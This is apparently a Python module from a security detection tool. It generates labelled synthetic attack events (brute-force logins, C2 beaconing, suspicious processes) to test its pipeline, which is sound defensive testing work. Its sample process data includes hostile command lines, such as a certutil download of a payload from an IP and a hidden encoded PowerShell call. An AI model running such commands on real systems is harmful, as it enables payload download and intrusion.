import socket
from datetime import datetime, timedelta, timezone
from typing import Any
from sqlalchemy.orm import Session

from models import AuditLog
from security.pipeline import process_raw_event

LOCAL_HOST = socket.gethostname() or "WORKSTATION-01"

SCENARIOS = [
    {
        "id": "repeated_auth_failures",
        "name": "Repeated Auth Failures",
        "description": "Simulates repeated failed logins (Event ID 4625) to test normalization, correlation, and brute-force scoring.",
        "default_target_ip": "198.51.100.24",
        "default_target_port": 3389,
    },
    {
        "id": "suspicious_network_communication",
        "name": "Suspicious Network C2",
        "description": "Simulates high-rate outbound beaconing to a test destination to test ML detection, firewall block, and verification.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 4444,
    },
    {
        "id": "unusual_process_activity",
        "name": "Unusual Process Activity",
        "description": "Simulates suspicious PowerShell/script execution (Event ID 4688) to test anomaly scoring and TreeSHAP explanation.",
        "default_target_ip": "198.51.100.55",
        "default_target_port": 8443,
    },
    {
        "id": "combined_incident",
        "name": "Combined Multi-Stage Attack",
        "description": "Simulates Recon -> Auth Brute Force -> Unusual Process -> Outbound C2 in one correlated incident.",
        "default_target_ip": "198.51.100.42",
        "default_target_port": 4444,
    },
]


def list_scenarios() -> list[dict]:
    return SCENARIOS


def run_demo_simulation(
    db: Session,
    scenario: str,
    target_ip: str = "198.51.100.42",
    target_port: int = 4444,
    event_count: int = 5,
) -> dict[str, Any]:
    """
    Demo Simulator Mode: generates clearly labelled synthetic events (mode='simulated',
    data_label='Simulated / test') and feeds them through the exact same pipeline as Live Mode.
    """
    sc_key = scenario.strip().lower()
    now = datetime.now(timezone.utc)
    raw_events: list[dict] = []

    if sc_key in ("repeated_auth_failures", "repeated auth failures", "repeated authentication failures"):
        scenario_title = "Repeated Auth Failures"
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 4)).isoformat()
            raw_events.append({
                "external_event_id": f"SIM-AUTH-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Auth)",
                "event_type": "Failed Authentication (4625)",
                "category": "Brute Force / Auth Failure",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 51000 + i,
                "destination_port": target_port or 3389,
                "protocol": "WINLOG",
                "username": "administrator" if i % 2 == 0 else "svc_backup",
                "event_code": "4625",
                "details": f"[SIMULATED] Repeated logon failure #{i+1} from {target_ip}",
                "failed_attempts": 10 + i * 2,
                "event_frequency_per_min": 18.0,
                "off_hours": 1.0,
                "external_ip_flag": 1.0,
            })

    elif sc_key in ("suspicious_network_communication", "suspicious network c2", "suspicious network communication"):
        scenario_title = "Suspicious Network C2"
        for i in range(max(3, event_count)):
            ts = (now - timedelta(seconds=(event_count - i) * 3)).isoformat()
            raw_events.append({
                "external_event_id": f"SIM-NET-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Network)",
                "event_type": "Outbound Beaconing / C2 Flow",
                "category": "Suspicious Network C2",
                "severity": "Critical",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "source_port": 54210 + i,
                "destination_port": target_port or 4444,
                "protocol": "TCP",
                "details": f"[SIMULATED] Outbound C2 connection #{i+1} to {target_ip}:{target_port or 4444}",
                "packet_rate": 420.0 + i * 25,
                "byte_rate": 98000.0 + i * 4500,
                "duration": 6.4,
                "syn_count": 18,
                "ack_count": 7,
                "event_frequency_per_min": 14.0,
                "external_ip_flag": 1.0,
            })

    elif sc_key in ("unusual_process_activity", "unusual process activity"):
        scenario_title = "Unusual Process Activity"
        cmds = [
            ("powershell.exe", "-NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA..."),
            ("cmd.exe", "/c whoami && net user && certutil -urlcache -f http://198.51.100.55/payload.bin"),
            ("mshta.exe", "C:\\Users\\Public\\Temp\\updater.hta"),
        ]
        for i in range(max(3, event_count)):
            pname, cmd_args = cmds[i % len(cmds)]
            ts = (now - timedelta(seconds=(event_count - i) * 5)).isoformat()
            raw_events.append({
                "external_event_id": f"SIM-PROC-{int(now.timestamp()*1000)}-{i}",
                "timestamp": ts,
                "host": LOCAL_HOST,
                "source": "Demo Simulator (Process)",
                "event_type": "Process Creation (4688)",
                "category": "Unusual Process Execution",
                "severity": "High",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "destination_port": target_port or 8443,
                "protocol": "HOST",
                "process_name": pname,
                "username": "WORKSTATION\\User",
                "event_code": "4688",
                "details": f"[SIMULATED] Suspicious process '{pname}' args: {cmd_args}",
                "process_suspicion_score": 0.88,
                "event_frequency_per_min": 8.0,
                "off_hours": 1.0,
            })

    elif sc_key in ("combined_incident", "combined multi-stage attack", "combined incident"):
        scenario_title = "Combined Multi-Stage Attack"
        stage_events = [
            {
                "source": "Demo Simulator (Network)",
                "event_type": "PortScan Probe",
                "category": "PortScan",
                "severity": "Medium",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 49110,
                "destination_port": 22,
                "protocol": "TCP",
                "details": f"[SIMULATED] Stage 1 Reconnaissance from {target_ip}",
                "packet_rate": 950.0,
                "byte_rate": 45000.0,
                "duration": 0.4,
                "syn_count": 32,
                "ack_count": 4,
                "event_frequency_per_min": 32.0,
            },
            {
                "source": "Demo Simulator (Auth)",
                "event_type": "Failed Authentication (4625)",
                "category": "Brute Force / Auth Failure",
                "severity": "High",
                "source_ip": target_ip,
                "destination_ip": "10.0.0.15",
                "source_port": 51200,
                "destination_port": 3389,
                "protocol": "WINLOG",
                "username": "administrator",
                "event_code": "4625",
                "details": f"[SIMULATED] Stage 2 Brute Force from {target_ip}",
                "failed_attempts": 16,
                "event_frequency_per_min": 20.0,
                "off_hours": 1.0,
            },
            {
                "source": "Demo Simulator (Process)",
                "event_type": "Process Creation (4688)",
                "category": "Unusual Process Execution",
                "severity": "High",
                "source_ip": "10.0.0.15",
                "destination_ip": "10.0.0.15",
                "process_name": "powershell.exe",
                "username": "WORKSTATION\\User",
                "event_code": "4688",
                "protocol": "HOST",
                "details": "[SIMULATED] Stage 3 Encoded PowerShell payload execution",
                "process_suspicion_score": 0.91,
                "event_frequency_per_min": 9.0,
                "off_hours": 1.0,
            },
            {
                "source": "Demo Simulator (Network)",
                "event_type": "Outbound Beaconing / C2 Flow",
                "category": "Suspicious Network C2",
                "severity": "Critical",
                "source_ip": "10.0.0.15",
                "destination_ip": target_ip,
                "source_port": 55020,
                "destination_port": target_port or 4444,
                "protocol": "TCP",
                "details": f"[SIMULATED] Stage 4 Outbound C2 beacon to {target_ip}:{target_port or 4444}",
                "packet_rate": 520.0,
                "byte_rate": 135000.0,
                "duration": 8.5,
                "syn_count": 20,
                "ack_count": 8,
                "event_frequency_per_min": 15.0,
                "external_ip_flag": 1.0,
            },
        ]
        for idx, base_ev in enumerate(stage_events):
            ev_copy = dict(base_ev)
            ev_copy["external_event_id"] = f"SIM-COMB-{int(now.timestamp()*1000)}-{idx}"
            ev_copy["timestamp"] = (now - timedelta(seconds=(len(stage_events) - idx) * 6)).isoformat()
            ev_copy["host"] = LOCAL_HOST
            raw_events.append(ev_copy)
    else:
        raise ValueError(f"Unknown demo scenario: {scenario}")

    created_events = []
    incidents_touched: dict[int, dict] = {}

    for raw in raw_events:
        ev_row, incident = process_raw_event(
            db,
            raw,
            mode="simulated",
            scenario_name=scenario_title,
        )
        created_events.append(ev_row.to_dict())
        if incident:
            incidents_touched[incident.id] = incident.to_dict(include_details=True)

    db.add(
        AuditLog(
            actor="demo_simulator",
            action="DEMO_SIMULATION_RUN",
            entity_type="Scenario",
            mode="simulated",
            details=f"Simulated '{scenario_title}' ({len(created_events)} events)",
            metadata_json={"target_ip": target_ip, "target_port": target_port, "incidents": list(incidents_touched.keys())},
        )
    )
    db.commit()

    return {
        "scenario": scenario_title,
        "mode": "simulated",
        "data_label": "Simulated / test",
        "disclaimer": "Simulated test events only — not real attacks.",
        "events_generated": len(created_events),
        "events": created_events,
        "incidents": list(incidents_touched.values()),
    }
